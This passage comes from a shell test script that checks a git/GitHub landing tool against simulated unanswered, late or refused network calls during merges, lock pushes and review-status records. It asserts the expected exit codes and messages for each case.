git --git-dir "$R/parent.git" update-ref -d refs/jsw/lock/landing; late done 1 'git * push *refs/jsw/lock/landing*'
is "16b. a story's hold taken, the answer lost: it is held" "$(lt_mlock "" XX-40 mlock_hold XX-40); $(lt_holds)" "0 ; XX-40"
late done 1 'git * push *refs/jsw/lock/landing*'
is "  …released, the answer lost: it is released" "$(lt_mlock "" XX-40 mlock_hold_end XX-40); $(lt_locks)" "0 ; "
late lost 1 'git * push *refs/jsw/lock/landing*'
is "  …no answer about it, and none there: can't tell" "$(lt_mlock "" XX-40 mlock_hold XX-40 | cut -c1-2)" "4 "
fi   # section 16b

if section 16c; then
echo "16c. late answers: the lander's commit"
# 29 December, landing 158: the member merged, the lander's commit pushed, then a slow fetch before the workspace's PR
lt_world n1 app; late done 1 'git * push *:refs/heads/feature/XX-5*'; late lost 1 'git * ls-remote *refs/heads/feature/XX-5*'; ck_go; L=$(ck_h parent)
is "16c. the lander's push done, no answer, and no word read back: the next read finds it, named as this call's, all landed" \
  "$(lt_said); $(field "$OUT" landed)" "0|merged||acme/app#11 acme/parent#4; $L"
lt_world n2 app; late done 1 'git * push *:refs/heads/feature/XX-5*'; ck_go
is "16c. …read back at once: the same" "$(lt_said); $(field "$OUT" landed)" "0|merged||acme/app#11 acme/parent#4; $(ck_h parent)"
lt_world n3 app; late lost 1 'git * push *:refs/heads/feature/XX-5*'; ck_go
is "16c. the lander's push not done: read again and landed, one commit" \
  "$(lt_said); $(field "$OUT" landed); $(git --git-dir "$R/parent.git" log --format=%s "$B5" | grep -c '^XX-5: land')" "0|merged||acme/app#11 acme/parent#4; $(ck_h parent); 1"
lt_world n4 app; late done 1 'git * push *:refs/heads/feature/XX-5*'; late lost 1 'git * ls-remote *refs/heads/feature/XX-5*'
# the workspace's fetch after the lander's push: the third of this call (its first read, the one after the member's merge)
late pass 2 'git * fetch *+refs/jsw/posted/*'; late lost 1 'git * fetch *+refs/jsw/posted/*'; ck_go; L=$(ck_h parent)
is "16c. 29 December: the member merged, the lander's commit pushed unanswered, then a slow fetch: unknown, all of it said" \
  "$(lt_said); $(field "$OUT" merged | cut -d' ' -f2); $(ck_err)" \
  "4||land acme/parent $L|acme/app#11; acme/app#11; fetch failed: $NOANS (acme/parent): acme/app#11 merged, the rest of the set isn't known: run it again"
contract_is repos-merge merge-landed-unanswered "$(printf '%s\n' "$OUT" | sed "s/$(tip parent "$B5" | cut -c1-12)/89abcdef0123/; s/^entry=$ck_n user/entry=16 policy/; s/^\(merged=app acme\/app#11\) .*/\1 0123456789ab/")"
ck_go; is "  …the next call finds the commit there, makes no other, and merges the workspace's PR last" \
  "$(lt_said); $(git --git-dir "$R/parent.git" log --format=%s "$B5" | grep -c '^XX-5: land')" "0|merged||acme/app#11 acme/parent#4; 1"
lt_world n5 app; late pass 2 'git * fetch *+refs/jsw/posted/*'; late lost 1 'git * fetch *+refs/jsw/posted/*'; ck_go; L=$(ck_h parent)
is "16c. …the push answered, then the slow fetch: the commit is named as landed" "$(lt_said); $(field "$OUT" landed)" "4|||acme/app#11; $L"
lt_world n6 app; late lost 9 'git * push *:refs/heads/feature/XX-5*'; ck_go
is "16c. the lander's push never answered: can't tell, never refused" "$(field "$OUT" exit) $(ck_merges) $(field "$OUT" unanswered | cut -d' ' -f1,2); $(ck_err | grep -c 'nothing done')" "4 acme/app#11 land acme/parent; 0"
late_off; ck_go; is "  …the next call lands it" "$(lt_said)" "0|merged||acme/app#11 acme/parent#4"
lt_world n7 app; late lost 1 'gh api -X POST repos/acme/parent/statuses/*'; ck_go
is "16c. the lander's own record unanswered: the commit is proven by the rule, and lands" "$(lt_said)" "0|merged||acme/app#11 acme/parent#4"

# the workspace's PR opened by the lander, its answer lost
lt_noroot() { mkworld "$1" app; ctl issue XX-5 Task "The fix"; push_change app "$B5" fix5.txt fix >/dev/null; ctl pr acme/app 11 "$B5" development; ck_okd "$(tip app "$B5")"; }
lt_npr() { python3 -c "import json; print(len(json.load(open('$FAKE_STATE/gh.json'))['repos']['acme/parent']['prs']))"; }
lt_noroot n8; late done 1 'gh pr create *'; ck_go; S=$(lt_said | cut -d'|' -f1,2); ck_go
is "16c. the landing PR opened, its answer lost: one PR, and it lands" "$S; $(lt_said | cut -d'|' -f1,2); $(lt_npr); $(ck_merges | wc -w | tr -d ' ')" "0|merged; 0|merged; 1; 2"
lt_noroot n9; late lost 1 'gh pr create *'; ck_go; S=$(lt_said | cut -d'|' -f1); late_off; ck_go
is "16c. …not opened: never refused, and it is opened once" "$( [ "$S" = 1 ] && echo refused || echo ok ); $(lt_said | cut -d'|' -f1,2); $(lt_npr)" "ok; 0|merged; 1"

# the lander by itself, and advance's
lt_world n10 app; ctl merge acme/app 11 >/dev/null; late done 1 'git * push *:refs/heads/feature/XX-5*'; late lost 1 'git * ls-remote *refs/heads/feature/XX-5*'
OUT=$(rp "$MAIN" land XX-5 --role reviewer)
is "16c. repos.sh land: a push done and unanswered is landed, its commit named" "$(field "$OUT" result) $(field "$OUT" commit | cut -c1-12) $(field "$OUT" exit)" "landed $(ck_h parent) 0"
lt_world n11 app; ctl merge acme/app 11 >/dev/null; late lost 9 'git * push *:refs/heads/feature/XX-5*'; OUT=$(rp "$MAIN" land XX-5 --role reviewer)
is "16c. …never answered: unknown, never refused" "$(field "$OUT" result) $(field "$OUT" exit)" "unknown 4"
lt_world n13 app; ctl merge acme/app 11 >/dev/null; late refused 9 'git * push *:refs/heads/feature/XX-5*'; OUT=$(rp "$MAIN" land XX-5 --role reviewer)
is "16c. …refused each time: refused" "$(field "$OUT" result) $(field "$OUT" exit)" "refused 1"
late_off; late lost 1 'git * push *:refs/heads/feature/XX-5*'; late refused 9 'git * push *:refs/heads/feature/XX-5*'; OUT=$(rp "$MAIN" land XX-5 --role reviewer)
is "16c. …unanswered once, then refused: unknown, the first may still come" "$(field "$OUT" result) $(field "$OUT" exit)" "unknown 4"
lt_world n14 app; late lost 1 'git * push *:refs/heads/feature/XX-5*'; late refused 19 'git * push *:refs/heads/feature/XX-5*'; ck_go
is "16c. …the same in a merge: unknown, the member named" "$(field "$OUT" exit) $(ck_merges) $(field "$OUT" unanswered | cut -d' ' -f1,2)" "4 acme/app#11 land acme/parent"
lt_world n12 app; ctl merge acme/app 11 >/dev/null; late lost 1 'git * push *refs/jsw/lock/landing*'; OUT=$(rp "$MAIN" land XX-5 --role reviewer)
is "16c. …no answer about the lock: unknown" "$(field "$OUT" result) $(field "$OUT" exit)" "unknown 4"
late lost 1 'git * push *refs/jsw/lock/XX-5*'; OUT=$(rp "$MAIN" advance XX-5 --role executor)
is "16c. advance, no answer about the lock: unknown" "$(field "$OUT" exit)" "4"
fi   # section 16c

if section 16d; then
echo "16d. late answers: record review"
# XX-8 with a member and the workspace's own PR: two heads, one verdict on each (29 December, run 1217)
lt_rec() { mkworld "$1" app; ctl issue XX-8 Task "Recorded"; B8=feature/XX-8-recorded
  push_change parent "$B8" work.txt w >/dev/null; push_change app "$B8" app.txt a >/dev/null
  ctl pr acme/parent 51 "$B8" development; ctl pr acme/app 52 "$B8" development; W8="$WT/worktree-XX-8"
  git -C "$MAIN" fetch -q origin; git -C "$MAIN" worktree add -q "$W8" -b "$B8" "origin/$B8" 2>/dev/null
  cp "$MAIN/.jst/jira-sdlc-tools.local.env" "$W8/.jst/"; git -C "$W8" submodule -q update --init app 2>/dev/null
  git -C "$W8/app" fetch -q origin; git -C "$W8/app" checkout -q -B "$B8" "origin/$B8"; HR=$(tip parent "$B8"); HM=$(tip app "$B8"); }
lt_put() { OUT=$( (cd "$W8" && JSW_RUN="${1}" bash "$P/repos.sh" record review "$2" --role reviewer; echo "exit=$?") 2>&1 | grep -v '^repos:'); }
lt_on() { python3 -c "import json; r=[s for s in json.load(open('$FAKE_STATE/gh.json'))['statuses'].get('$1', []) if s['context'] == 'jsw/review']; print(r[-1]['description'].split(' run ')[-1] if r else 'none')"; }
lt_keys() { printf '%s\n' "$OUT" | grep -E '^(recorded|missing|unknown|exit)=' | cut -d' ' -f1 | paste -sd' ' -; }
lt_rec o1; late done 1 "gh api -X POST repos/acme/parent/statuses/$HR *"; lt_put 1217 approved
is "16d. 29 December: the first status written, answered too late: both recorded, both said" \
  "$(lt_keys); $(lt_on "$HR") $(lt_on "$HM"); $(git --git-dir "$R/parent.git" log -1 --format=%B refs/jsw/posted/XX-8 | grep -c '^posted=')" "recorded=parent#51 recorded=app#52 exit=0; app:1217 app:1217; 2"
lt_rec o2; late lost 1 "gh api -X POST repos/acme/parent/statuses/$HR *"; lt_put 1217 approved
is "16d. the first not written, no answer: the second is tried all the same, and each is said" "$(lt_keys); $(lt_on "$HR") $(lt_on "$HM")" "recorded=app#52 missing=parent#51 exit=4; none app:1217"
is "  …in one sentence, both sides" "$(field "$OUT" error)" \
  "the verdict is on app#52 and not on parent#51 ($NOANS (acme/parent), and GitHub doesn't show it): run the same command again, it is safe"
lt_put 1217 approved; is "  …the same command again records it" "$(lt_keys); $(lt_on "$HR") $(lt_on "$HM")" "recorded=parent#51 recorded=app#52 exit=0; app:1217 app:1217"
lt_rec o3; late refused 1 "gh api -X POST repos/acme/parent/statuses/$HR *"; lt_put 1217 approved
is "16d. the first refused by GitHub: the second is recorded, exit 1, GitHub's words" "$(lt_keys); $(field "$OUT" missing | cut -d' ' -f3-)" \
  "recorded=app#52 missing=parent#51 exit=1; gh: Resource not accessible by personal access token (HTTP 403) (acme/parent)"
lt_rec o4; late lost 1 "gh api -X POST repos/acme/parent/statuses/$HR *"; late lost 1 "gh api graphql *object(oid:*"; lt_put 1217 approved
is "16d. it can't be read back either: said as not known" "$(lt_keys); $(field "$OUT" error)" \
  "recorded=app#52 unknown=parent#51 exit=4; the verdict is on app#52 and whether it is on parent#51 isn't known ($NOANS (acme/parent)): run the same command again, it is safe"
lt_rec o5; ctl status "$HR" jsw/review success "v1 approved · reviewer · run app:1200"; late lost 1 "gh api -X POST repos/acme/parent/statuses/$HR *"; lt_put 1217 approved
is "16d. another run's verdict on that head isn't taken for this one's" "$(lt_keys); $(lt_on "$HR")" "recorded=app#52 missing=parent#51 exit=4; app:1200"
lt_rec o6; ctl status "$HR" jsw/review success "v1 approved · reviewer · run app:1217" other-account; late lost 1 "gh api -X POST repos/acme/parent/statuses/$HR *"; lt_put 1217 approved
is "16d. nor the same words from another account" "$(lt_keys)" "recorded=app#52 missing=parent#51 exit=4"
lt_rec o7; ctl status "$HR" jsw/review failure "v1 changes requested · reviewer · run app:1217"; late lost 1 "gh api -X POST repos/acme/parent/statuses/$HR *"; lt_put 1217 approved
is "16d. nor this run's other verdict" "$(lt_keys)" "recorded=app#52 missing=parent#51 exit=4"
lt_rec o8; push_change app "$B8" app.txt moved >/dev/null; lt_put 1217 approved
is "16d. a push between the review and the record: refused before any post" "$(field "$OUT" exit); $(lt_on "$HR") $(lt_on "$HM")" "1; none none"
lt_rec o11; late lost 1 "gh api -X POST repos/acme/parent/statuses/$HR *"; lt_put 1217 approved; lt_put 1300 changes-requested; S=$(lt_keys); lt_put 1217 approved
is "16d. repeated after another reviewer's verdict: refused, and nothing is replaced, on the head it had missed neither" \
  "$S; $(lt_keys); $(lt_on "$HR") $(lt_on "$HM"); $(field "$OUT" error)" \
  "recorded=parent#51 recorded=app#52 exit=0; exit=1; app:1300 app:1300; another run's verdict was recorded after this run's on app#52 (v1 changes requested · reviewer · run app:1300): nothing is recorded over it, review again in a new run"
lt_put 1300 changes-requested; is "  …the later run's own repeat is safe" "$(lt_keys); $(lt_on "$HR") $(lt_on "$HM")" "recorded=parent#51 recorded=app#52 exit=0; app:1300 app:1300"
lt_put 1301 approved; is "  …and a new run's first verdict replaces an older one, as ever" "$(lt_keys); $(lt_on "$HR") $(lt_on "$HM")" "recorded=parent#51 recorded=app#52 exit=0; app:1301 app:1301"
lt_rec o13; lt_put 1217 approved; ctl status "$HR" jsw/review failure "v1 changes requested · reviewer · run app:1300" other-account; lt_put 1217 approved
is "16d. repeated after the same words from another account: not a later verdict (only this account's are), recorded" "$(lt_keys); $(lt_on "$HR") $(lt_on "$HM")" "recorded=parent#51 recorded=app#52 exit=0; app:1217 app:1217"
lt_rec o12; late lost 1 "gh api repos/acme/parent/commits/$HR/statuses*"; lt_put 1217 approved
is "16d. what is on a head can't be read: nothing is posted there, the other one is recorded" "$(lt_keys); $(lt_on "$HR") $(lt_on "$HM")" "recorded=app#52 unknown=parent#51 exit=4; none app:1217"
lt_rec o9; late lost 1 'git * push *refs/jsw/lock/XX-8*'; lt_put 1217 approved
is "16d. no answer about the lock: unknown, nothing posted" "$(field "$OUT" exit); $(lt_on "$HR") $(lt_on "$HM")" "4; none none"
lt_rec o10; late lost 9 "gh api -X POST repos/*/statuses/* *"; lt_put 1217 changes-requested
is "16d. none written: both are named, never recorded" "$(lt_keys); $(printf '%s\n' "$OUT" | grep -c '^record=')" "missing=parent#51 missing=app#52 exit=4; 0"
fi   # section 16d

if section 16e; then
echo "16e. late answers: each call of a landing to GitHub unanswered in turn, done or not"
# The landing as the app makes it (its name, a new entry per call, again after exit 4), a member and the workspace's PR:
# whatever call gets no answer, no call refuses, each PR is merged once, and the lander makes one commit. Four shards side
# by side, a world each.
le_go() { CK_HOLDER="landing 163 (pc)" ck_go; }
for s in 0 1 2 3; do lt_world "p$s" app; cp -a "$W" "$W.base"; done
late pass 999 net; le_go; N=$(late_hits)
is "16e. the healthy landing" "$(lt_said); $([ "$N" -gt 20 ] && echo counted)" "0|merged||acme/app#11 acme/parent#4; counted"
le_shard() {   # le_shard <0-3> — every fourth call, done and not done: a line per landing that didn't end as the healthy one
  local how k i ends hit got
  use "p$1"
  for how in done lost; do for k in $(seq 1 "$N"); do
    [ $((k % 4)) -eq "$1" ] || continue
    rm -rf "$W"; cp -a "$W.base" "$W"; [ "$k" -eq 1 ] || late pass $((k - 1)) net; late "$how" 1 net
    ends=""; for i in 1 2 3 4; do le_go; ends="$ends$(field "$OUT" exit)"; [ "$(field "$OUT" exit)" = 4 ] || break; done
    hit=$(grep "^$how " "$FAKE_STATE/late.log" | cut -c1-150); echo tried >> "$LAB/le-tried"
    got="$(ck_merges); $(git --git-dir "$R/parent.git" log --format=%s "$B5" | grep -c '^XX-5: land')"
    case "$ends:$(field "$OUT" state):$got:${hit:+reached}" in
      0:merged:"acme/app#11 acme/parent#4; 1:reached"|40:merged:"acme/app#11 acme/parent#4; 1:reached") ;;
      *) echo "$k $how: exits $ends, merged $got: ${hit:-never reached}" ;;
    esac
  done; done; }
for s in 0 1 2 3; do le_shard "$s" > "$LAB/le-bad$s" 2>&1 & done; wait
is "16e. one call unanswered in each landing ($N calls, done and not done): all land within two calls, each PR merged once" \
  "$(cat "$LAB"/le-bad?)$(grep -c . "$LAB/le-tried")" "$((N * 2))"
fi   # section 16e

sections_check
echo
echo "check-machine: $PASS passed, $FAIL failed"
[ "$FAIL" -eq 0 ]
